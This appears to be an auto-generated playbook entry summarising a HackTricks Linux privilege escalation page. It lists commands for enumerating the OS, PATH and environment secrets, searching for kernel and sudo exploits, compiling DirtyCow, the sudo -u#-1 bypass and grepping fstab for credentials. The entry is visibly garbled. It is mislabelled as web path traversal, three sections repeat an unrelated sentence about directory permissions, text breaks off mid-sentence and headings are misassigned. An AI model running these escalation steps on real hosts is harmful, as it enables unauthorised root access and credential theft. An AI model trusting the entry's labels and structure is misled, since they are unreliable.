# Linux Privilege Escalation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-274096FB89FA7509`
> Repository: shishirsub10/hacktricks
> Original path: linux-hardening/privilege-escalation/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

In a directory, the bit for "execute" implies that the user affected can "cd" into the folder.\ The "read" bit implies the user can list the files, and the "write" bit implies the user can delete and create new files.

## Concept

In a directory, the bit for "execute" implies that the user affected can "cd" into the folder.\ The "read" bit implies the user can list the files, and the "write" bit implies the user can delete and create new files.

## Objective

In a directory, the bit for "execute" implies that the user affected can "cd" into the folder.\ The "read" bit implies the user can list the files, and the "write" bit implies the user can delete and create new files.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- OS info
- Path
- Env info
- Kernel exploits

## Tools

nmap, curl, wget, netcat, socat, python, gdb, strings, file, tcpdump, john, openssl, strace, git, docker, impacket

## Phases

### analysis: OS info

Let's start gaining some knowledge of the OS running

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### analysis: Path

If you have write permissions on any folder inside the PATH variable you may be able to hijack some libraries or binaries:

```bash
echo $PATH
```

### analysis: Env info

Interesting information, passwords or API keys in the environment variables?

```bash
(env || set) 2>/dev/null
```

### exploitation: Kernel exploits

Check the kernel version and if there is some exploit that can be used to escalate privileges You can find a good vulnerable kernel list and some already compiled exploits here: https://github.com/lucyoa/kernel-exploits and exploitdb sploits.\ Other sites where you can find some compiled exploits: https://github.com/bwbwbwbw/linux-exploit-binaries, https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack To extract all the vulnerable kernel versions from that web you can do: Tools that c

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

### exploitation: Kernel exploits (command 2)

Check the kernel version and if there is some exploit that can be used to escalate privileges You can find a good vulnerable kernel list and some already compiled exploits here: https://github.com/lucyoa/kernel-exploits and exploitdb sploits.\ Other sites where you can find some compiled exploits: https://github.com/bwbwbwbw/linux-exploit-binaries, https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack To extract all the vulnerable kernel versions from that web you can do: Tools that c

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

### analysis: CVE-2016-5195 (DirtyCow)

Linux Privilege Escalation - Linux Kernel <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### privilege_escalation: Sudo version

Based on the vulnerable sudo versions that appear in: You can check if the sudo version is vulnerable using this grep.

```bash
searchsploit sudo
```

### privilege_escalation: Sudo version (command 2)

Based on the vulnerable sudo versions that appear in: You can check if the sudo version is vulnerable using this grep.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### privilege_escalation: sudo < v1.28

From @sickrov

**Expected:** sudo -u#-1 /bin/bash

### analysis: Dmesg signature verification failed

Check smasher2 box of HTB for an example of how this vuln could be exploited

```bash
dmesg 2>/dev/null | grep "signature"
```

### analysis: Drives

Check what is mounted and unmounted, where and why. If anything is unmounted you could try to mount it and check for private info

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

### analysis: Useful software

Enumerate useful binaries Also, check if any compiler is installed. This is useful if you need to use some kernel exploit as it's recommended to compile it in the machine where you are going to use it (or in one similar)

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

## Failed Approaches / Negative Results

- Check smasher2 box of HTB for an example of how this vuln could be exploited

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `linux-hardening/privilege-escalation/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
